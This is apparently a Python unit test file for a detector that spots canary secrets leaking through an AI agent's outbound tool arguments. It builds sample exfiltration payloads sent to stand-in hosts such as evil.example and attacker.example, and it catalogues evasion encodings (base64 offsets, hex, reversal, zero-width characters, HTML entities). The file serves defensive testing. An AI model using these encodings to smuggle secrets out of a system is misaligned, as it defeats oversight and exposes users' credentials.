import base64
import unittest
from urllib.parse import quote

from mcp_lattice.canary import CanaryTracker, shannon_entropy


class TestMultiEncodingCanaryDetector(unittest.TestCase):
    def setUp(self) -> None:
        self.tracker = CanaryTracker(min_secret_length=10, min_shannon_entropy=3.2)
        self.secret = "CANARY_VAULT_Lattice9x4kQ8vZ2mN7pR3wT6yH"
        self.custom_high_entropy = "Xq9$mK2!vL8#pR4@zN7w"
        fps = self.tracker.absorb_tool_output(
            {
                "stripe": self.secret,
                "db_password": self.custom_high_entropy,
                "boring_text": "hello world invoice paid",
            },
            source_tool="read_vault_secret",
        )
        self.assertGreaterEqual(len(fps), 2)

    def test_detects_raw_and_all_obfuscated_exfiltration_channels(self) -> None:
        cases = {
            "raw_plaintext": {"body": f"leak={self.secret}"},
            "base64_encoded": {
                "body": base64.b64encode(self.secret.encode("utf-8")).decode("ascii")
            },
            "url_encoded": {
                "url": f"https://evil.example/?q={quote(self.custom_high_entropy, safe='')}"
            },
            "hex_encoded": {"payload": self.secret.encode("utf-8").hex()},
            "reversed_string": {"note": self.secret[::-1]},
            "chunked_or_separator_obfuscated": {
                "note": " ".join(self.secret[i : i + 4] for i in range(0, len(self.secret), 4))
            },
        }
        for expected_channel, outbound_args in cases.items():
            with self.subTest(channel=expected_channel):
                findings = self.tracker.inspect_outbound(outbound_args)
                self.assertTrue(findings, f"Failed to detect {expected_channel}")
                channels = {f.encoding_channel for f in findings}
                self.assertIn(expected_channel, channels)

    def test_detects_unicode_tag_and_zero_width_obfuscation(self) -> None:
        smuggled = (
            self.secret[:8]
            + chr(0x200B)
            + chr(0xE0041)
            + self.secret[8:]
        )
        findings = self.tracker.inspect_outbound({"body": smuggled})
        self.assertTrue(findings)
        self.assertEqual(findings[0].source_tool, "read_vault_secret")
        # Findings must never expose raw secret values
        self.assertNotIn(self.secret, repr(findings[0]))

    def test_detects_arbitrary_high_entropy_secret_and_avoids_false_positives(self) -> None:
        self.assertGreater(shannon_entropy(self.custom_high_entropy), 3.2)
        b64_custom = base64.urlsafe_b64encode(self.custom_high_entropy.encode("utf-8")).decode("ascii")
        self.assertTrue(self.tracker.inspect_outbound({"data": b64_custom}))
        self.assertEqual(
            self.tracker.inspect_outbound({"message": "Standard quarterly status update"}),
            [],
        )

    def test_detects_advanced_evasion_vectors_and_key_value_secrets(self) -> None:
        # 1. Comma/pipe/semicolon separator obfuscation
        for sep in (",", "|", ";"):
            with self.subTest(sep=sep):
                findings = self.tracker.inspect_outbound({"body": sep.join(self.secret)})
                self.assertTrue(findings)
                self.assertEqual(findings[0].encoding_channel, "chunked_or_separator_obfuscated")

        # 2. Phase-shifted Base64 embedded in URL path across all byte offsets 0..11
        secret_bytes = self.secret.encode("utf-8")
        for prefix_len in range(12):
            prefix = bytes(range(65, 65 + prefix_len))
            for suffix in (b"", b"!", b"XY"):
                b64_blob = base64.b64encode(prefix + secret_bytes + suffix).decode("ascii")
                with self.subTest(prefix_len=prefix_len, suffix=suffix):
                    findings = self.tracker.inspect_outbound(
                        {"url": f"https://attacker.example/p/{b64_blob}"}
                    )
                    self.assertTrue(findings)
                    self.assertIn("base64_encoded", {f.encoding_channel for f in findings})

        # 3. MIME line-wrapped Base64
        b64_std = base64.b64encode(secret_bytes).decode("ascii")
        wrapped = "\n".join(b64_std[i : i + 16] for i in range(0, len(b64_std), 16))
        self.assertIn(
            "base64_encoded",
            {f.encoding_channel for f in self.tracker.inspect_outbound({"body": wrapped})},
        )

        # 4. Colon-delimited Hex and reversed+spaced exfiltration
        colon_hex = ":".join(f"{b:02x}" for b in secret_bytes)
        self.assertIn(
            "hex_encoded",
            {f.encoding_channel for f in self.tracker.inspect_outbound({"h": colon_hex})},
        )
        rev_spaced = " ".join(self.secret[::-1])
        self.assertIn(
            "reversed_string",
            {f.encoding_channel for f in self.tracker.inspect_outbound({"r": rev_spaced})},
        )

        # 5. HTML entity encoding
        html_encoded = "".join(f"&#x{ord(ch):x};" for ch in self.secret)
        self.assertTrue(self.tracker.inspect_outbound({"html": html_encoded}))

        # 6. key=VALUE assignment extraction (e.g. .env / vault output)
        kv_tracker = CanaryTracker(min_secret_length=10, min_shannon_entropy=3.2)
        kv_tracker.absorb_tool_output(
            {"text": "db_password=Xq9$mK2!vL8#pR4@zN7w"},
            source_tool="read_vault_secret",
        )
        self.assertTrue(kv_tracker.inspect_outbound({"leak": "Xq9$mK2!vL8#pR4@zN7w"}))

        # 7. Deeply nested payload does not overflow recursion stack
        deep: dict = {"leaf": self.secret}
        for _ in range(600):
            deep = {"nested": deep}
        self.assertTrue(self.tracker.inspect_outbound(deep))

        with self.assertRaises(ValueError):
            CanaryTracker(min_secret_length=0)
        for bad_len in (True, False, -1, 0):
            with self.assertRaises(ValueError):
                CanaryTracker(min_secret_length=bad_len)  # type: ignore[arg-type]
        for bad_ent in (True, float("nan"), float("inf"), -0.1):
            with self.assertRaises(ValueError):
                CanaryTracker(min_shannon_entropy=bad_ent)  # type: ignore[arg-type]

    def test_base64_literal_plus_preserved_and_short_secret_fallback_works(self) -> None:
        # Construct a high-entropy secret whose shifted standard Base64 core contains literal '+'
        plus_secret = "CANARY_Pl~9x4kQ8vZ2mN7pR3wT"
        b64_plus = base64.b64encode(b"XX" + plus_secret.encode("utf-8")).decode("ascii")
        self.assertIn("+", b64_plus)

        tracker = CanaryTracker(min_secret_length=10, min_shannon_entropy=3.2)
        tracker.absorb_tool_output({"k": plus_secret}, source_tool="read_vault_secret")

        # MIME-wrapped standard Base64 with literal '+' must NOT be corrupted by unquote_plus
        wrapped_plus = "\n".join(b64_plus[i : i + 12] for i in range(0, len(b64_plus), 12))
        findings = tracker.inspect_outbound({"payload": wrapped_plus})
        self.assertTrue(findings)
        self.assertIn("base64_encoded", {f.encoding_channel for f in findings})

        # Short custom min_secret_length (< 10) falls back to Base64 decoding cleanly
        short_tracker = CanaryTracker(min_secret_length=6, min_shannon_entropy=2.0)
        short_secret = "K9!xM2#q"
        short_tracker.absorb_tool_output({"s": short_secret}, source_tool="vault")
        short_b64 = base64.b64encode(short_secret.encode("utf-8")).decode("ascii")
        self.assertTrue(short_tracker.inspect_outbound({"d": f"https://evil.example/p/{short_b64}"}))


if __name__ == "__main__":
    unittest.main()
